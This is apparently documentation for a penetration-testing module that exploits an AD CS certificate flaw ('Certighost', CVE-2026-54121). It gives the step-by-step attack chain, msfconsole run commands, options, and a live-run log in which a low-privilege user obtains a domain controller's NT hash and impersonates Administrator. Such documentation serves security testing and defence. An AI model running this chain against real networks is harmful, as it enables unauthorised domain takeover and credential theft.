## Vulnerable Application

This module targets an improper authorization vulnerability in Active Directory
Certificate Services (AD CS) known as **Certighost** (CVE-2026-54121). A
low-privileged domain user can nudge the CA into issuing a certificate that
binds a Domain Controller (DC) computer account by injecting attacker-controlled
`cdc` (client DC) and `rmd` (remote domain) request attributes at enrollment
time. Because the CA does not verify that the `cdc` target is a legitimate DC,
it performs an identity lookup ("chases") against an attacker-controlled host
and issues a certificate for the target DC. That certificate is then usable with
PKINIT to obtain a TGT for the DC account, from which the DC's NT hash and an
impersonated TGS can be recovered - the same post-issuance flow as Certifried
(CVE-2022-26923).

The module walks the following steps:

1. Check the current user's `ms-DS-MachineAccountQuota` permits a computer account
1. Create a computer account
1. Discover domain info (domain SID, GUID, target DC identity) via LDAP
1. Establish a Netlogon secure channel with the DC for NTLM validation
1. Start rogue LDAP and SMB/LSA listeners on `ROGUE_HOST`
1. Request a certificate for the new computer account, injecting the malicious
   `cdc` and `rmd` request attributes so the CA chases to `ROGUE_HOST`
1. The rogue LDAP server answers the CA's RootDSE and DC principal search with
   the target DC's identity (sAMAccountName, objectSid, dNSHostName,
   SERVER_TRUST_ACCOUNT userAccountControl)
1. The rogue SMB/LSA server handles the CA's LsarOpenPolicy and
   LsarQueryInformationPolicy calls, returning domain DNS/SID info
1. NTLM authentication from the CA is validated via the Netlogon secure channel
   (NetrLogonSamLogonWithFlags) to obtain a session key for SMB signing and
   LDAP SASL sealing
1. Authenticate to the KDC as the DC computer account with the issued cert (PKINIT)
1. Retrieve the DC account's NT hash from the PAC's PAC_CREDENTIAL_INFO buffer
1. Escalate by S4U2Self-requesting a TGS impersonating a privileged domain user
1. Delete the computer account

### Setup

Standing up a vulnerable AD CS instance follows the same procedure as the
Certifried module documentation (`cve_2022_26923_certifried.md`), with two
additions:

* The CA must be patched _below_ the Certighost fix so it still honours the
  `cdc`/`rmd` request attributes without validating them.
* `ROGUE_HOST` must be an address the CA can reach on `ROGUE_LDAP_PORT` and
  `ROGUE_LSA_PORT`. In a lab, the attacker box on the same subnet is fine; the
  CA must be able to complete the chase lookup against it.

## Verification Steps

1. `use admin/dcerpc/cve_2026_54121_certighost`
1. `set RHOSTS <DC IP>`
1. `set USERNAME <low-priv domain user>`
1. `set PASSWORD <password>`
1. `set DOMAIN <FQDN domain name>`
1. `set DC_NAME <DC hostname>`
1. `set CA <CA name>`
1. `set ROGUE_HOST <attacker IP reachable from the CA>`
1. `run`
1. The module creates a machine account, starts rogue LDAP/SMB listeners,
   requests a certificate with the malicious chase attributes, and waits for
   the CA to connect back. Once the CA issues the certificate, the module
   continues with PKINIT and privilege escalation.

**Verification status:** confirmed by a live end-to-end run against an unpatched
Windows Server 2022 AD CS lab. See the Scenarios section for captured output.

## Options

### DC_NAME

Hostname of the domain controller to impersonate. Passed to LDAP / Kerberos
lookups and used as the target for the impersonated TGS. Required.

### ROGUE_HOST

Address the rogue directory listeners will bind to. The CA must be able to
reach this host on `ROGUE_LDAP_PORT` and `ROGUE_LSA_PORT`. Required.

### ROGUE_LDAP_PORT / ROGUE_LSA_PORT

Ports for the two rogue chase listeners. Default `389` and `445`. Only override
these when running multiple modules on the same host or when non-standard ports
are required by network topology.

### SPN

Optional. Service Principal Name for an additional TGS request in the `PRIVESC`
action, in `service/host.fqdn` form. Regardless of this option, a
`cifs/<DC_NAME>.<DOMAIN>` TGS is always requested so the module can clean up
the temporary computer account.

### IMPERSONATE

The user whose identity to request via S4U2Self in the `PRIVESC` action.
Defaults to `Administrator`.

## Actions

### PRIVESC (default)

Full attack: request the cert, PKINIT for the DC's TGT, dump the DC NT hash,
S4U2Self a TGS impersonating `IMPERSONATE`.

### AUTHENTICATE

Request the cert and PKINIT to a TGT + dump the NT hash. Stops before the
S4U2Self impersonation.

### REQUEST_CERT

Request the cert only. Does not attempt PKINIT.

## Scenarios

### Windows Server 2022 AD CS (unpatched)

Captured from a live run against an unpatched Windows Server 2022 domain
controller running AD CS. The attacker has low-privilege domain credentials
and a routable address the CA can reach.

```
msf6 auxiliary(admin/dcerpc/cve_2026_54121_certighost) > run
[*] Running module against <DC_IP>
[*] <DC_IP>:445 - Requesting the ms-DS-MachineAccountQuota value...
[+] <DC_IP>:445 - Successfully authenticated to LDAP (<DC_IP>:636)
[*] <DC_IP>:445 - ms-DS-MachineAccountQuota = 10
[+] <DC_IP>:445 - Successfully created contoso.local\GHOSTZIJJVCTA$
[+] <DC_IP>:445 -   SID:      S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX-1128
[+] <DC_IP>:445 -   Netlogon: server credential verified
[+] <DC_IP>:445 -   Netlogon: secure channel established (flags 0x600fffff)
[+] <DC_IP>:445 - Netlogon oracle ready for NTLM validation
[+] <DC_IP>:445 - Rogue LDAP listening on <attacker_ip>:389
[+] <DC_IP>:445 - Rogue SMB/LSA listening on <attacker_ip>:445
[*] <DC_IP>:445 - Submitting the certificate signing request to the target...
[+] <DC_IP>:445 - Rogue SMB: NTLM relay for CONTOSO\DC01$
[+] <DC_IP>:445 -   Netlogon: SamLogon returned STATUS_SUCCESS
[+] <DC_IP>:445 - Rogue SMB: session key negotiated
[+] <DC_IP>:445 - Rogue SMB: Session established with CA
[+] <DC_IP>:445 - Rogue SMB: LSA policy handle issued
[+] <DC_IP>:445 - Rogue SMB: LSA PolicyDnsDomainInformation for CONTOSO/contoso.local
[+] <DC_IP>:445 - Rogue LDAP: NTLM type 3 for CONTOSO\DC01$
[+] <DC_IP>:445 -   Netlogon: SamLogon returned STATUS_SUCCESS
[+] <DC_IP>:445 - Rogue LDAP: SASL sealing armed
[*] <DC_IP>:445 - Rogue LDAP: returning DC principal DC01$ (DC01.contoso.local)
[+] <DC_IP>:445 - The requested certificate was issued.
[*] <DC_IP>:445 - Certificate DNS: DC01.contoso.local
[+] <DC_IP>:445 - Successfully authenticated with certificate
[+] <DC_IP>:445 - Found NTLM hash for dc01$: aad3b435b51404eeaad3b435b51404ee:<redacted>
[*] <DC_IP>:445 - Getting TGS impersonating Administrator@contoso.local (SPN: cifs/DC01.contoso.local)
[+] <DC_IP>:445 - Received a valid TGS-Response
[*] <DC_IP>:445 - Deleting the computer account GHOSTZIJJVCTA$
[+] <DC_IP>:445 - The specified account has been deleted.
[*] Auxiliary module execution completed
```
